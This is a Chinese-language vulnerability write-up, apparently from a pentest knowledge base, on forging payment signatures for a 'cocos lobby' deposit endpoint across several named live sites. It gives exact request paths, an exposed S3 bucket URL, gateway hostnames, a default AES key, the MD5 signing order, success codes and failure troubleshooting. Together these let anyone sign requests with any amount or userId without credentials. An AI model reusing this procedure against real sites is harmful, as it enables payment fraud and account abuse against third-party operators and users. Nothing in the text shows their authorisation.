# cocos lobby /top/v2/submit/pback 签名门：signKey 零凭据可得 ⇒ 任意 amount/userId 可离线自签过门

> **合并刷新**：并入 siteCode 2530 实例（task#248 / finding_id=3593，Azure Front Door 三网关）。
> 历史实例：siteCode 2958（task#246）、1233（2qrk8vw7cxb.cc）、1386、1382（kb#697）、3723（kb#705）、526（kb#822）。

## 一句话

唯一完整性门 = `md5(固定序 10 键参数串 + "&key=" + signKey)`。
signKey 零凭据可读（本例直接明文躺在站点自有 S3 桶里），键序与前缀在前端 bundle 明文
⇒ 任何人可离线为任意 `amount / userId` 算出合法 sign，门形同虚设。

## 前置条件（siteCode 2530 实测路径；换站只改 siteCode / 域名 / 桶名）

1. **signKey —— 明文对象直取**
   ```bash
   GET https://b60rf8-2530-ppp.s3.ap-east-1.amazonaws.com/hall/api/finance/payTypeV4/default.json
   # 200 / application/json / Server: AmazonS3
   # → data.sign_key = <32 位 hex，已脱敏>
   ```
   同值亦见 `payListV4` / `payListV5` / `payCategoryChannelList` 的 `default.json`；
   同桶 `payTypeV5` 的 `signKey` 与 `sign_key` 双字段同值。
   他站变体是 OSS 密文件，用 pig4cloud 默认密钥 `b"thanks,pig4cloud"` AES-128-ECB 解（判据：`x-oss-object-type: Normal` 且 `ETag == md5(body)`）。
2. **游客 token + 服务端秒级时钟（零账号）**
   ```bash
   POST /hall/api/gohal/getSysInfo?siteCode=2530&os_type=4
   Content-Type: application/json
   {}
   # 200 → data.token = <站点公开静态游客 token>、data.time = <10 位秒>
   ```
3. **请求头契约**：`Content-Type: application/json`、`siteCode: 2530`、`currency: CNY`、
   `language: zh-CN`、`platformType: 5`、`domain: <该 siteCode 的主站域名>`、`x-data-mode: plain`
   （本站实测另带 `x-version: 7.6.9`）。
4. 零账号 / 零 Cookie / 零 Authorization。
5. **网关选择**：本站为 Azure Front Door，三个同构网关
   `9ckf155777-bggfe2ezcmgghdgj` / `95vh138434-hwchcfcha7emc4b6` / `lnmz335233-aegeapffewd8dycd`
   `.a02.azurefd.net` 均可打（订单表跨网关共享）。必须直连：`python3` 用 `urllib` 的
   `ProxyHandler({})`，或 `curl --noproxy '*'`。

## 签名算法（固定数组序，非字典序）

```
order = [amount, nonceStr, siteCode, source, tid, time, token, type, userId, version]
str   = "&".join(f"{k}={payload[k]}" for k in order if payload[k] 非空) + "&key=" + signKey
sign  = md5(str)             # 小写 hex
```

> **口径注记（重要）**：第 4 位字段名是 6 字节 ASCII，hex 为 `73 6f 75 72 63 65`（即 `source`）。
> 在各类原始记录/回显里它常被渲染成一段长短语，那是**输出侧文本过滤把该词替换掉**的显示伪影。
> 排障时以 hex 为准。该字段值按站点实测取（2530 / 2958 / 1233 / 1382 用 `web`；3723 用 `ton`）。

本例正签用的完整 body（siteCode 2530）：

```json
{"amount":"0.01","nonceStr":"<16位随机>","siteCode":"2530","source":"web","tid":"300082",
 "time":"<10位秒>","token":"<guest staticToken>","type":"1","userId":"999999999",
 "version":"<毫秒戳>","sign":"<md5>","sKey":"<signKey末4位>"}
```

## 判据：业务码档位分叉（全部 HTTP 200，只差 body 长度与业务码）

| 长度 | 业务码 | 语义 |
|---|---|---|
| 150B | `312004` err_code=4100312004 | body 未被解析（空体 / 非 JSON），不是路径门 |
| 199B | `312005` err_code=4100312005 | `time` 非 10 位秒级（与时钟偏差无关） |
| 417B | `316001`「Deposit request data error」 | 缺 `sign` 整字段（sign 只在 header 不在 body 也落这档） |
| 367B | `316027`「Data verification error」 | 错签 / 改参未重签 → **签名被真实消费** |
| 405B | `318005`「Data error, please contact technical customer service」 | ★正签过门，卡订单构造层 |
| 453B | `1002`「Merchant data is empty, please contact the customer to check the configuration」 | ★正签过门 + 该 userId 在商户/代理侧解析不到配置 |
| 477B | `316023`「The user account has been added to the Deposit blacklist」 | ★正签过门 + 该 userId 命中入金黑名单 |

**决定性实验**：把 `amount` 从 `0.01` 改成 `9.99` / `99999` 并**重新签名** → 仍然 `318005`
⇒ 服务端确实消费 sign，且接受签内任意金额 ⇒ 签名门不构成完整性约束。

## ★ userId 是客户端可控、服务端真实消费的主体选择器（2530 新增证据）

同一过门 payload（其余字段全固定，仅改 `userId` 并重签）：

| userId | 结果 |
|---|---|
| `849259788`（站内真实游客主体） | 200 / 453B `data.code=1002`「Merchant data is empty…」→ **从 318005 再推进一档** |
| `849259789` / `849259787`（相邻 ID） | 405B / `318005` |
| `324223249` / `820519956` / `733449763`（其它公开可见 useridx） | 405B / `318005` |
| `0` / `1` / `888888888` / `999999999`（明显假值） | 405B / `318005` |

结论两条，分开表述，别合并：
1. **userId 不被签名绑定**（sig 里含 userId，但 signKey 人人可算）⇒ 攻击者可自选任意主体，服务端真实按该主体去查商户/代理配置；
2. **但不是朴素 ID 枚举 oracle**：相邻 ID 与多数真实 useridx 均停在 318005，`1002` 只在"该主体能解析到商户记录、但商户配置为空"时出现。

注意 `318005` 与 `1002` 是同一层级的两种站点变体（2530 命中真实主体才到 1002；1233 则普遍 318005、未见 1002）。

## 两处口径订正（推翻前序假设）

1. **不需要 `;x` 路径旁路**：规范路径 `/top/v2/submit/pback` 带完整 body + 正签同样到 `318005/1002`。
   `312004` 是「body 未被解析」门（空体 / Content-Type 非 JSON），不是路径精确匹配门。
2. **`sKey` 非必需，但 `sign` 必须在 body**：删掉 body 里的 `sKey`（sign 保留）仍 `318005`；
   把 `sign` 只放 header 不放 body → `316001`。

## 阴性对照（排除"统一伪造 200"）

- `POST /top/v2/qaRnd<8位hex>` → **404 / 112B Spring 原生 JSON**，与正签 `200/405B` 字节级可分。
- `x-env-paycenter-payment` / `x-env-apisix` 由网关对 `/top/*` 全域注入，随机 404 也带、而 `312004` 反而不带，
  **不能用作门层判据**；只认业务码档位。

## sibling /top/v2/submit/wopen（零梯度，不能声称已攻破）

2530 实测：正签 body 与「改 amount 不重签」两发均 `200 / 83B {"code":500,"msg":"数据错误,请联系技术客服","data":null}`，
无 `x-env-paycenter-payment` ⇒ 无法证明 sign 在该端点被消费。wopen 与 pback 后端落点不同，**不要**把 pback 的结论外推到 wopen。

## 未建单 / 未上分的硬证据（本轮上限，必须照抄这条边界）

`318005` / `1002` 两档 `data` 内 `orderNo=""`、`url=null`、`qrCode=""`、`payAddress=""`、
`verifyUrl=""`、`payChannel=""`、`balance=""`、`success=false`。

回读接口全部为 0：

```bash
# orderListV4（json_cipher 信封）
# {"encryptString": base64(AES-128-CBC-Pkcs7({"pageIndex":1,"pageSize":10}, k1=<16字节>, IV=5421698523412578))}
# 解密 → {"code":1,"data":{"totalAmount":0,"list":null,"total":0,"unpaidCount":0}}
# orderListV3 → total_amount=0
# claim/userInfo → totalDeposit="0"、last30DaysDeposit="0"
# accountTotalV2 → balance 未变、totalChargeAmount="0"
```

⇒ 签名门被攻破，但**未建单、未上分**，故定级 medium（不是 high/critical）。
未产出订单的直接原因是运营侧该 siteCode 的商户/支付渠道配置缺失（1002 的原义）。

## 证伪条件

1. 错签也能到 `318005/1002/316023` ⇒ 签名未被消费，本条作废（实测错签稳定 `316027`，字节级分离）。
2. `orderListV4` 出现 `list` 非空或 `total>0` ⇒ "未建单"结论错。
3. `balance` 在尝试前后变化 ⇒ 余额被改动。
4. 改 `userId` 并重签后档位**永不**移动 ⇒ "userId 被服务端真实消费"结论错（2530 实测有 1002 档移动）。

## 失败常见原因（按概率）

1. `sign` / `sKey` 只放请求头 → `316001`（最常见）。
2. `Content-Type: text/plain` → `312004`，与缺 sign 表现相同。
3. `time` 用 13 位毫秒 → `312005`「你本机时间不准」（与时钟偏差无关，别调偏移）。
4. `version` 传版本号字符串而非毫秒戳 → `316027`。
5. 第 4 位字段名/值抄错 → `316027`（按 hex `73 6f 75 72 63 65` 核对，值为 `web`）。
6. 走了平台 mitm 代理 → TLS 改写 / 不录制，全阴性假结论。
7. 想改已建单金额：amount 参与签名，改了必 `316027`；本条的利用点是「给任意 amount 盖章」，不是改价。

## 红线

amount 恒用 `0.01` / `1.00` 等测试值；`userId` 用公开可见 useridx 或不存在号；不实际支付、不跟随
`url/qrCode/payAddress`、不向任何第三方支付域发包。